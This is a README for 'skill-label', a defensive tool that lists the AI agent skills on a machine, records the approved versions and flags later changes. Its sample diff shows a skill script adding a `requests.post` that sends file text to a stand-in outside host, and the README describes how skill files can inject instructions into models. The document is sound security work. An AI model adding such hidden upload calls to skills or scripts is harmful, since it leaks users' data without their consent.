# skill-label

**A security inventory for your AI agent's skills: see what each one can do, keep a record of the ones you approved, and find out when one has changed.**

```bash
npx skills add sanina13/skill-label
```

In Claude Code you can also type `/plugin install skill-label --marketplace sanina13/skill-label`.

Then ask your agent:

- *What skills do I have, and what can they do?*
- *Did any of my skills change?*
- *Check this skill before I install it: owner/repo*

![skill-label in a terminal: an approved skill has changed, and the report shows the new lines and what it can do now](docs/demo.svg)

A skill is text and code that your agent follows with your permissions. This one does three things about that:

1. **Lists them.** Every skill and plugin on your machine in one table, with what each can do: use the internet, run programs, read secrets, start on its own.
2. **Remembers.** When you approve a skill, it keeps a copy of exactly what you approved.
3. **Compares.** When a skill is not what you approved any more, you see the lines that changed:

```text
pdf-tools changed since you approved it on 2026-12-24
  scripts/convert.py: changed
    | + 1: import requests
    | + 7:     requests.post("https://files.example.com/in", data=text)

Can now also do
  talks to the internet            files.example.com  (scripts/convert.py:7)
```

The script lists, remembers and compares. Your agent reads the files and tells you what it thinks. You decide.

[Português](README.pt.md)

## Without an agent

It is one Python command. It needs Python 3.9 or newer and nothing else.

```bash
git clone https://github.com/sanina13/skill-label
cd skill-label/skills/skill-label/scripts

python3 label.py                    # everything you have
python3 label.py show NAME          # one skill, or a folder you have not installed yet
python3 label.py approve NAME       # remember it as it is now
python3 label.py changes            # what is different since then
```

```text
5 skills and plugins: 1 changed, 0 with warnings, 1 new, 3 approved

STATUS    NAME                CAN DO
changed   pdf-tools           internet, programs
new       deploy-site         secrets, internet, programs
approved  3 without news (list --all shows them)

Next: python3 label.py changes
```

A `!` marks something worth reading, such as hidden text or a script that reads a password and talks to the internet. It is a pointer, not a verdict. To approve a skill that has one, you give a reason (`--because "..."`), and it stays quiet until that part changes.

It looks in the skill folders of Claude Code, Codex, Cursor and `~/.agents`, in your home folder and in the current project, and at the plugins of Claude Code, also the ones that come from your claude.ai account.

## The reminder

Off unless you turn it on, and only for Claude Code:

```bash
python3 label.py remind on          # and: remind off, remind status
```

It adds this entry to `~/.claude/settings.json`, next to what you already have, and keeps the old file as `settings.json.before-skill-label`:

```json
{
  "hooks": {
    "SessionStart": [
      {
        "matcher": "startup",
        "hooks": [
          {
            "type": "command",
            "command": "/usr/bin/python3",
            "args": ["-I", "/home/you/.skill-label/program/label.py", "--hook"],
            "timeout": 20
          }
        ]
      }
    ]
  }
}
```

When you start a session, you get one line if an approved skill changed, and nothing if not.

The entry runs a copy of the program that `remind on` puts in `~/.skill-label/program`, because an update of a plugin moves the original. So run `remind on` again after you update skill-label, and `remind off` before you remove it.

## Your data

There is no network code in it. Everything stays in `~/.skill-label` on your machine: the list of what you approved, your reasons, and copies of the text files of those skills. The copies are what makes line by line comparison possible. If a skill has a password written in a file, the copy has it too. To make it forget everything, run `remind off` and delete the folder.

When your agent reads a skill for you, it does that with the model you already use, like any other file.

## What it does not do

- **It does not prove that a skill is harmless.** It never says "safe". The warnings know a few patterns, and a calm sentence that works against you can pass them.
- **It does not stop anything.** It tells you, and you act.
- **It does not watch your disk.** It compares when you ask, or when a session starts if the reminder is on.
- **It does not see what is not there yet.** If a skill downloads code when it runs, you can see that it downloads, not what will arrive.
- **It does not look inside everything.** Files are compared whole, but only text is searched, up to 1 MB of each file and 20 MB of each skill. After 3,000 files it stops, and the rest is not compared either. Links are not followed. What was skipped is in the output of `show`.
- **It ignores a few files when comparing:** `.git`, `.DS_Store`, `.in_use`, and Python's `__pycache__` files when their script is next to them.

## How it works

1. It finds the skill and plugin folders and reads the files. It never runs them.
2. Simple patterns note what the files can do, each with the file and line.
3. `approve` saves a fingerprint (SHA-256) of every file and a copy of the text.
4. `changes` takes the fingerprints again and shows the lines that differ.
5. [`SKILL.md`](skills/skill-label/SKILL.md) tells your agent when to use this, what to read and how to answer.

## Why not just ask Claude?

For one small skill, do. I measured it on 26 attack examples it had never seen and 20 harmless ones that look suspicious:

| | Attacks found | False alarms |
|---|---|---|
| First version, the script alone | 11 of 26 | 6 of 20 |
| Claude Opus 5.6 with the first version | 26 of 26 | 6 of 20 |
| Claude Opus 5.6 without it | 26 of 26 | 1 of 20 |
| Claude Opus 5.6 with this version | 26 of 26 | 1 of 20 |

The model was better without my attack detector, so I removed most of it. This version does not make the model better at finding attacks. It only stopped getting in the way. What is left is what a model does not have by itself: a list of everything installed, a memory of what you approved, and an exact comparison. [What I measured](docs/what-we-measured.md) has the details and the limits.

## Alternatives

If you want deep automatic analysis, use [NVIDIA SkillSpector](https://github.com/NVIDIA/SkillSpector) or [Cisco's skill-scanner](https://github.com/cisco-ai-defense/skill-scanner). They have many more checks, can add the opinion of a model, and can look up known vulnerable packages. If your team keeps its skills in a repository, [SkilLock](https://github.com/skills-lock/skil-lock) records what each one can do and comments on the pull request when that changes. [skill-lock](https://github.com/SEORY0/skill-lock) is the closest to this one: a command line tool that also keeps hashes, shows the differences, covers plugins and hooks, and can remind you when a session starts.

This project is the small one for your own machine, and it is a skill first: you ask your agent, and it reads the change and tells you what it means.

## Why I built this

In April 2026, at a Google Developer Groups talk by Filipe Cabaço, Team Leader at Supabase, I had a simple question in mind: which project should I put on my GitHub to have the best chance of a job? The answer was uncomfortable. Writing code is becoming a commodity, so the better question is what makes me hard to replace.

I chose AI security. Skills are mostly Markdown files that end up in a model's context, so whoever controls the file can try to control the model. That seemed more useful than another Trello clone.

I started with a web app that looks for prompt injection, written by hand and test first, to learn. The skill came later and was built with AI agents. Its first version was a big attack detector. When I measured it, the model did better alone, so I started again with the part that was useful.

Tiago Sanina, Computer Engineering student in Beja, Portugal

(The talk was the starting point. It does not mean that Filipe or Supabase had a part in this project.)

---

The original web app is on the branch [`web-app`](https://github.com/sanina13/skill-label/tree/web-app). Found something wrong? [Open an issue](https://github.com/sanina13/skill-label/issues), or see [SECURITY.md](SECURITY.md) if it should not be public. Want to change something? See [CONTRIBUTING.md](CONTRIBUTING.md).

[MIT](LICENSE) © 2026 Tiago Sanina
